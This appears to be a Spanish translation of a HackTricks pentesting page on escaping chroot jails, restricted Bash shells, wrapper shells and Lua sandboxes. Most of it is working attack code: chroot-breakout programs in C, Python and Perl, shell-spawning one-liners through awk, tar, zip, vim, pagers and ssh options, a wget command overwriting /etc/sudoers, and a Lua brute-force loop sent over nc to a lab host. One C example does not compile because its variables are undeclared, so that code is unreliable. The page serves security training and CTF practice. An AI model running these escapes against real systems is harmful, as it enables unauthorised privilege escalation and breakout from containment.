# <span class="translation-source-anchor" id="escaping-de-jails"></span><span class="translation-source-anchor" id="escaping-from-jails"></span>Escapar de las jaulas

{{#include ../../banners/hacktricks-training.md}}

## **GTFOBins**

**Busca en** [**https://gtfobins.github.io/**](https://gtfobins.github.io) **si puedes ejecutar cualquier binario con la propiedad «Shell»**

## <span class="translation-source-anchor" id="chroot-escapes"></span>Escapes de chroot

De [Wikipedia](https://en.wikipedia.org/wiki/Chroot#Limitations): el mecanismo chroot **no está diseñado para proteger** contra la manipulación intencionada por parte de **usuarios** (**root**) **con privilegios**. En la mayoría de los sistemas, los contextos chroot no se anidan correctamente y los programas dentro de un chroot **con privilegios suficientes pueden ejecutar un segundo chroot para escapar**.\
Por lo general, esto significa que para escapar necesitas ser root dentro del chroot.<sup>[[4]](#references)</sup>

> [!TIP]
> La **herramienta** [**chw00t**](https://github.com/earthquake/chw00t) se creó para aprovechar los siguientes escenarios y escapar de `chroot`.<sup>[[1]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="root--cwd"></span>Root + directorio de trabajo actual

> [!WARNING]
> Si eres **root** dentro de un chroot, **puedes escapar** creando **otro chroot**. Esto se debe a que dos chroots no pueden coexistir (en Linux), así que, si creas una carpeta y luego **creas un nuevo chroot** en esa carpeta, estando **fuera de ella**, quedarás **fuera del nuevo chroot** y, por lo tanto, estarás en el sistema de archivos.
>
> Esto ocurre porque normalmente chroot NO cambia tu directorio de trabajo al indicado, por lo que puedes crear un chroot pero estar fuera de él.<sup>[[4]](#references)[[5]](#references)</sup>

Normalmente no encontrarás el binario `chroot` dentro de una jaula chroot, pero **podrías compilar, subir y ejecutar** un binario:

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("chroot-dir", 0755);
    chroot("chroot-dir");
    for(int i = 0; i < 1000; i++) {
        chdir("..");
    }
    chroot(".");
    system("/bin/bash");
}
```

</details>

<details>

<summary>Python</summary>

```python
#!/usr/bin/python
import os
os.mkdir("chroot-dir")
os.chroot("chroot-dir")
for i in range(1000):
    os.chdir("..")
os.chroot(".")
os.system("/bin/bash")
```

</details>

<details>

<summary>Perl</summary>

```perl
#!/usr/bin/perl
mkdir "chroot-dir";
chroot "chroot-dir";
foreach my $i (0..1000) {
    chdir ".."
}
chroot ".";
system("/bin/bash");
```

</details>

### <span class="translation-source-anchor" id="root--saved-fd"></span>Root + descriptor de archivo guardado

> [!WARNING]
> Esto es similar al caso anterior, pero aquí el **atacante guarda un descriptor de archivo del directorio actual** y luego **crea el chroot en una carpeta nueva**. Por último, como tiene **acceso** a ese **descriptor de archivo** **fuera** del chroot, accede a él y **escapa**.<sup>[[4]](#references)[[5]](#references)</sup>

<details>

<summary>C: break_chroot.c</summary>

```c
#include <sys/stat.h>
#include <stdlib.h>
#include <unistd.h>

//gcc break_chroot.c -o break_chroot

int main(void)
{
    mkdir("tmpdir", 0755);
    dir_fd = open(".", O_RDONLY);
    if(chroot("tmpdir")){
        perror("chroot");
    }
    fchdir(dir_fd);
    close(dir_fd);
    for(x = 0; x < 1000; x++) chdir("..");
    chroot(".");
}
```

</details>

### <span class="translation-source-anchor" id="root--fork--uds-unix-domain-sockets"></span>Root + bifurcación + UDS (sockets de dominio Unix)

> [!WARNING]
> Los descriptores de archivo se pueden pasar mediante sockets de dominio Unix, así que:
>
> - Crear un proceso hijo (fork)
> - Crear un UDS para que el proceso padre y el hijo puedan comunicarse
> - Ejecutar chroot en el proceso hijo, en una carpeta diferente
> - En el proceso padre, crea un descriptor de archivo de una carpeta que esté fuera del chroot del nuevo proceso hijo
> - Pasa ese descriptor de archivo al proceso hijo mediante el UDS
> - El proceso hijo cambia al directorio de ese descriptor y, como está fuera de su chroot, escapará de la jaula.<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="root--mount"></span>Root + montaje

> [!WARNING]
>
> - Montar el dispositivo raíz (/) en un directorio dentro del chroot
> - Hacer chroot en ese directorio
>
> Esto es posible en Linux.<sup>[[5]](#references)</sup>

### Root + /proc

> [!WARNING]
>
> - Montar procfs en un directorio dentro del chroot (si aún no está montado)
> - Buscar un PID que tenga una entrada root/cwd diferente, como: /proc/1/root
> - Hacer chroot en esa entrada.<sup>[[4]](#references)[[5]](#references)[[7]](#references)</sup>

### ¿Root? + fork

> [!WARNING]
>
> - Crear un proceso hijo mediante fork, hacer chroot en una carpeta distinta, más profunda en el sistema de archivos, y cambiar a ese directorio
> - Desde el proceso padre, mover la carpeta donde está el proceso hijo a una carpeta anterior al chroot de los procesos hijos
> - Este proceso hijo se encontrará fuera del chroot.<sup>[[5]](#references)</sup>

### ptrace

> [!WARNING]
>
> - Que un proceso pueda adjuntarse con `ptrace` depende de las credenciales, las capacidades y los módulos de seguridad habilitados, como Yama; por tanto, las políticas del sistema pueden restringir la depuración entre procesos del mismo usuario.<sup>[[8]](#references)</sup>
> - Si se permite la conexión, podrías usar ptrace para adjuntarte a un proceso y ejecutar shellcode en su interior ([consulta este ejemplo](../interesting-files-permissions/linux-capabilities.md#cap_sys_ptrace)).<sup>[[5]](#references)[[8]](#references)</sup>

## <span class="translation-source-anchor" id="bash-jails"></span>Jaulas de Bash

### <span class="translation-source-anchor" id="root--fd-guardado"></span><span class="translation-source-anchor" id="enumeration"></span>Enumeración

Obtener información sobre la jaula:

```bash
echo $0
echo $SHELL
echo $PATH
env
export
pwd
set -o
compgen -c | sort -u
enable -a
type -a bash sh rbash ssh vi vim less more man awk find tar zip git scp script 2>/dev/null
```

### <span class="translation-source-anchor" id="modify-path"></span>Modificar PATH

Comprueba si puedes modificar la variable de entorno PATH.<sup>[[2]](#references)</sup>

```bash
echo $PATH #See the path of the executables that you can use
PATH=/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin #Try to change the path
echo /home/* #List directory
```

### <span class="translation-source-anchor" id="usando-vim"></span><span class="translation-source-anchor" id="using-vim"></span>Usar vim

Si Vim está disponible, establece su opción `shell` en un shell que puedas ejecutar e invoca `:shell`.<sup>[[10]](#references)</sup>

```bash
:set shell=/bin/sh
:shell
```

### <span class="translation-source-anchor" id="pagers-and-help-viewers"></span>Paginadores y visores de ayuda

Muchos entornos restringidos siguen teniendo disponibles **paginadores** o **visores de ayuda** . Por lo general, es más rápido aprovecharlos que intentar reconstruir `PATH`.

```bash
less /etc/hosts
!/bin/sh

man man
!/bin/sh

man '-H/bin/sh #' man
```

Si `git` está disponible, su opción `--paginate` envía la salida a `less` o a `$PAGER`, lo cual resulta útil cuando se puede escapar del paginador.<sup>[[9]](#references)</sup>

```bash
PAGER='/bin/sh -c "exec sh 0<&1"' git -p help
# Or: git help config
# Then inside the pager: !/bin/sh
```

### <span class="translation-source-anchor" id="one-liners-comunes-de-gtfobins"></span><span class="translation-source-anchor" id="common-gtfobins-one-liners"></span>Comandos de una línea habituales de GTFOBins

Una vez que sepas a qué binarios puedes acceder, prueba primero los comandos obvios para iniciar un shell:

```bash
awk 'BEGIN {system("/bin/sh")}'
find . -exec /bin/sh \; -quit
tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
zip /tmp/zip.zip /etc/hosts -T --unzip-command='sh -c /bin/sh'
script /dev/null -c bash
ssh localhost /bin/sh
```

Si solo puedes **inyectar argumentos** en un comando permitido (en lugar de ejecutarlo libremente), consulta también **GTFOArgs**.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="crear-script"></span><span class="translation-source-anchor" id="create-script"></span>Crear un script

Comprueba si puedes crear un archivo ejecutable cuyo contenido sea _/bin/bash_

```bash
red /bin/bash
> w wx/path #Write /bin/bash in a writable and executable path
```

### <span class="translation-source-anchor" id="obtener-bash-desde-ssh"></span><span class="translation-source-anchor" id="get-bash-from-ssh"></span>Obtener Bash mediante SSH

Si accedes mediante SSH, a menudo puedes pedirle al servidor que ejecute un **programa diferente** en lugar del shell de inicio de sesión restringido.<sup>[[14]](#references)</sup>

```bash
ssh -t user@<IP> bash # Get directly an interactive shell
ssh user@<IP> -t "/bin/sh"
ssh user@<IP> -t "bash --noprofile -i"
ssh user@<IP> -t "() { :; }; sh -i "
```

Si `ssh` es uno de los pocos binarios permitidos localmente, recuerda que también se puede aprovechar como **GTFOBin**; sus opciones `LocalCommand` y `ProxyCommand` ejecutan comandos auxiliares configurados localmente.<sup>[[14]](#references)[[15]](#references)</sup>

```bash
ssh localhost /bin/sh
ssh -o PermitLocalCommand=yes -o LocalCommand=/bin/sh localhost
ssh -o ProxyCommand=';/bin/sh 0<&2 1>&2' x
```

### <span class="translation-source-anchor" id="declare"></span>Declarar

En Bash, una referencia por nombre redirige las asignaciones a otra variable, mientras que añadir un elemento a `BASH_CMDS` incorpora ese comando a la tabla hash interna de comandos de Bash.<sup>[[11]](#references)[[12]](#references)</sup>

```bash
declare -n PATH; export PATH=/bin;bash -i

BASH_CMDS[shell]=/bin/bash;shell -i
```

### Wget

La opción `-O` de Wget escribe el contenido descargado en el archivo de salida especificado; si se puede escribir en esa ruta, esto puede sobrescribir un archivo como `/etc/sudoers`.<sup>[[13]](#references)</sup>

```bash
wget http://127.0.0.1:8080/sudoers -O /etc/sudoers
```

### <span class="translation-source-anchor" id="wrappers-de-shell-restringidos-git-shell-rssh-lshell"></span><span class="translation-source-anchor" id="restricted-shell-wrappers-git-shell-rssh-lshell"></span>Envoltorios de shell restringidos (`git-shell`, `rssh`, `lshell`)

Algunos entornos no te llevan a un `rbash` normal, sino a **envoltorios** como `git-shell`, `rssh` o `lshell`:

- `git-shell` solo acepta comandos de Git del lado del servidor y cualquier comando presente en `~/git-shell-commands/`. Si ese directorio existe, ejecuta `help` para enumerar las acciones personalizadas permitidas. Si puedes **escribir** ahí, cualquier ejecutable que coloques en ese directorio estará disponible.<sup>[[3]](#references)</sup>
- `rssh` / `lshell` suelen permitir únicamente operaciones con `scp`, `sftp`, `rsync` o similares a las de Git. En esos casos, céntrate primero en las **formas de escribir archivos** : carga `authorized_keys`, un archivo de inicio del shell o un script auxiliar en una ubicación donde puedas escribir y luego vuelve a conectarte con `ssh -t ...`.
- Si el envoltorio solo filtra la línea de comandos, enumera los binarios disponibles y luego vuelve a **GTFOBins / GTFOArgs**.

### <span class="translation-source-anchor" id="other-tricks"></span>Otros trucos

Comprueba también:

- [**Fireshell Security - Técnicas para escapar de shells restringidas de Linux**](https://fireshellsecurity.team/restricted-linux-shell-escaping-techniques/)
- [**SANS - Cómo escapar de shells restringidas de Linux**](https://www.sans.org/blog/escaping-restricted-linux-shells)
- [**GTFOBins**](https://gtfobins.org/)
- [**GTFOArgs**](https://gtfoargs.github.io/)

**También podría resultar interesante esta página:**

{{#ref}}
../linux-basics/bypass-linux-restrictions/
{{#endref}}

## <span class="translation-source-anchor" id="python-jails"></span>Jails de Python

En la siguiente página encontrarás trucos para escapar de las jails de Python:


{{#ref}}
../../generic-methodologies-and-resources/python/bypass-python-sandboxes/
{{#endref}}

## <span class="translation-source-anchor" id="lua-jails"></span>Jails de Lua

En esta página puedes encontrar las funciones globales a las que tienes acceso dentro de Lua: [https://www.gammon.com.au/scripts/doc.php?general=lua_base](https://www.gammon.com.au/scripts/doc.php?general=lua_base).<sup>[[16]](#references)</sup>

Las funciones estándar `load`, `string.char` y `os.execute` pueden crear y ejecutar este bloque de código cuando están disponibles.<sup>[[16]](#references)</sup>

```bash
load(string.char(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))()
```

También se puede obtener una función de tabla con `rawget` en lugar de usar la sintaxis con punto.<sup>[[16]](#references)</sup>

```bash
print(string.char(0x41, 0x42))
print(rawget(string, "char")(0x41, 0x42))
```

Usa `pairs` para enumerar una tabla de biblioteca.<sup>[[16]](#references)</sup>

```bash
for k,v in pairs(string) do print(k,v) end
```

El orden en que `pairs` enumera los índices de una tabla no está especificado, así que no dependas de que una función determinada aparezca primero. Si necesitas ejecutar una función específica, puedes realizar un ataque de fuerza bruta cargando distintos entornos de Lua y llamando a la primera función de la biblioteca.<sup>[[16]](#references)</sup>

```bash
#In this scenario you could BF the victim that is generating a new lua environment
#for every interaction with the following line and when you are lucky
#the char function is going to be executed
for k,chr in pairs(string) do print(chr(0x6f,0x73,0x2e,0x65,0x78)) end

#This attack from a CTF can be used to try to chain the function execute from "os" library
#and "char" from string library, and the use both to execute a command
for i in seq 1000; do echo "for k1,chr in pairs(string) do for k2,exec in pairs(os) do print(k1,k2) print(exec(chr(0x6f,0x73,0x2e,0x65,0x78,0x65,0x63,0x75,0x74,0x65,0x28,0x27,0x6c,0x73,0x27,0x29))) break end break end" | nc 10.10.10.10 10006 | grep -A5 "Code: char"; done
```

**Obtener un shell interactivo de Lua**: Si estás dentro de un shell de Lua limitado, puedes obtener un nuevo shell de Lua (y, con suerte, sin restricciones) llamando a `debug.debug()`, que inicia un modo interactivo.<sup>[[16]](#references)</sup>

```bash
debug.debug()
```

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Chw00t: Cómo escapar de varias soluciones chroot (Bucsay Balazs, charla y diapositivas de DeepSec)](https://www.youtube.com/watch?v=UO618TeyCWo)
- [2] [Manual de referencia de GNU Bash – El shell restringido](https://www.gnu.org/software/bash/manual/html_node/The-Restricted-Shell.html)
- [3] [git-shell – Git Documentation](https://git-scm.com/docs/git-shell)
- [4] [chroot(2) – página del manual de Linux](https://man7.org/linux/man-pages/man2/chroot.2.html)
- [5] [chw00t – herramienta para escapar de chroot](https://github.com/earthquake/chw00t)
- [6] [unix(7) – página del manual de Linux](https://man7.org/linux/man-pages/man7/unix.7.html)
- [7] [proc_pid_root(5) – página del manual de Linux](https://man7.org/linux/man-pages/man5/proc_pid_root.5.html)
- [8] [ptrace(2) – página del manual de Linux](https://man7.org/linux/man-pages/man2/ptrace.2.html)
- [9] [git – Git Documentation](https://git-scm.com/docs/git)
- [10] [:shell – documentación de Vim](https://vimhelp.org/various.txt.html#%3Ashell)
- [11] [Comandos integrados de Bash – Manual de referencia de GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Builtins.html)
- [12] [Variables de Bash – Manual de referencia de GNU Bash](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [13] [Manual de GNU Wget](https://www.gnu.org/software/wget/manual/wget.html)
- [14] [ssh(1) – página del manual de OpenBSD](https://man.openbsd.org/ssh)
- [15] [ssh_config(5) – página del manual de OpenBSD](https://man.openbsd.org/ssh_config)
- [16] [Manual de referencia de Lua 5.4](https://www.lua.org/manual/5.4/manual.html)
- [17] [GTFOArgs: lista de vectores de explotación de inyección de argumentos](https://gtfoargs.github.io/)

{{#include ../../banners/hacktricks-training.md}}
